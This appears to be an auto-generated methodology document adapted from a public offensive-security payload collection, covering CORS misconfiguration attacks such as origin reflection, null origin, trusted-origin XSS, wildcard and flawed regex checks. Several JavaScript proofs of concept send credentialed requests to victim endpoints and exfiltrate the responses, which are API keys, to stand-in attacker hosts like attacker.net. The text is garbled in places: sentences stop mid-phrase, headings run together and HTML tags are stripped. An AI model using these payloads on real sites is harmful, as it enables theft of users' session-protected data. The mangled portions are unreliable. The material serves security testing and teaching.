# CORS Misconfiguration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-721CC3B3F547855B`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: CORS Misconfiguration/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CORS%20Misconfiguration/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Requirements Methodology Origin Reflection Null Origin XSS on Trusted Origin Wildcard Origin without Credentials Expanding the Origin Labs References

## Concept

This PoC requires that the respective JS script is hosted at evil.com or

## Objective

Reproduce the documented solution for CORS Misconfiguration and recover the flag.

## Prerequisites

- BURP HEADER> Origin: https://evil.com VICTIM HEADER> Access-Control-Allow-Credential: true VICTIM HEADER> Access-Control-Allow-Origin: https://evil.com OR Access-Control-Allow-Origin: null

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerable Implementation
- Proof Of Concept
- Proof Of Concept (command 2)

## Tools

burpsuite

## Phases

### analysis: Vulnerable Implementation

Perform the documented Vulnerable Implementation step.

**Expected:** GET /endpoint HTTP/1.1
Host: victim.example.com
Origin: https://evil.com
Cookie: sessionid=... 

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true 

{"[private API key]"}

### analysis: Proof Of Concept

This PoC requires that the respective JS script is hosted at evil.com or

```js
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://victim.example.com/endpoint',true); 
req.withCredentials = true;
req.send();

function reqListener() {
    location='//attacker.net/log?key='+this.responseText; 
};
```

### analysis: Proof Of Concept (command 2)

This PoC requires that the respective JS script is hosted at evil.com or

Documented artifact:

     
         CORS PoC
         
             Exploit
         
         
             function cors() {
             var xhr = new XMLHttpRequest();
             xhr.onreadystatechange = function() {
                 if (this.readyState == 4 && this.status == 200) {
                 document.getElementById("demo").innerHTML = alert(this.responseText);
                 }
             };
              xhr.open("GET",
                       "https://victim.example.com/endpoint", true);
             xhr.withCredentials = true;
             xhr.send();
             }

### analysis: Vulnerable Implementation

It's possible that the server does not reflect the complete Origin header but that the null origin is allowed. This would look like this in the server's response:

**Expected:** GET /endpoint HTTP/1.1
Host: victim.example.com
Origin: null
Cookie: sessionid=... 

HTTP/1.1 200 OK
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true 

{"[private API key]"}

### analysis: Proof Of Concept

This can be exploited by putting the attack code into an iframe using the data URI scheme. If the data URI scheme is used, the browser will use the null origin in the request:

Documented artifact:

  var req = new XMLHttpRequest();
  req.onload = reqListener;
  req.open('get','https://victim.example.com/endpoint',true);
  req.withCredentials = true;
  req.send();

  function reqListener() {
    location='https://attacker.example.net/log?key='+encodeURIComponent(this.responseText);
   };
">

### analysis: XSS on Trusted Origin

If the application does implement a strict whitelist of allowed origins, the exploit codes from above do not work. But if you have an XSS on a trusted origin, you can inject the exploit coded from above in order to exploit CORS again.

```bash
https://trusted-origin.example.com/?xss=CORS-ATTACK-PAYLOAD
```

**Fallback:** If the application does implement a strict whitelist of allowed origins, the exploit codes from above do not work.

### analysis: Wildcard Origin without Credentials

If the server responds with a wildcard origin *, the browser does never send the cookies. However, if the server does not require authentication, it's still possible to access the data on the server. This can happen on internal servers that are not accessible from the Internet. The attacker's website can then pivot into the internal network and access the server's data without authentication.

```bash
* is the only wildcard origin
https://*.example.com is not valid
```

### analysis: Vulnerable Implementation

Perform the documented Vulnerable Implementation step.

**Expected:** GET /endpoint HTTP/1.1
Host: api.internal.example.com
Origin: https://evil.com

HTTP/1.1 200 OK
Access-Control-Allow-Origin: *

{"[private API key]"}

### analysis: Proof Of Concept

Perform the documented Proof Of Concept step.

```js
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://api.internal.example.com/endpoint',true); 
req.send();

function reqListener() {
    location='//attacker.net/log?key='+this.responseText; 
};
```

### analysis: Vulnerable Implementation (Example 1)

In this scenario any prefix inserted in front of example.com will be accepted by the server.

**Expected:** GET /endpoint HTTP/1.1
Host: api.example.com
Origin: https://evilexample.com

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evilexample.com
Access-Control-Allow-Credentials: true 

{"[private API key]"}

### analysis: Proof of Concept (Example 1)

This PoC requires the respective JS script to be hosted at evilexample.com

```js
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://api.example.com/endpoint',true); 
req.withCredentials = true;
req.send();

function reqListener() {
    location='//attacker.net/log?key='+this.responseText; 
};
```

### analysis: Vulnerable Implementation (Example 2)

In this scenario the server utilizes a regex where the dot was not escaped correctly. For instance, something like this: ^api.example.com$ instead of ^api\.example.com$. Thus, the dot can be replaced with any letter to gain access from a third-party domain.

**Expected:** GET /endpoint HTTP/1.1
Host: api.example.com
Origin: https://apiiexample.com

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://apiiexample.com
Access-Control-Allow-Credentials: true 

{"[private API key]"}

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `CORS Misconfiguration/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CORS%20Misconfiguration/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
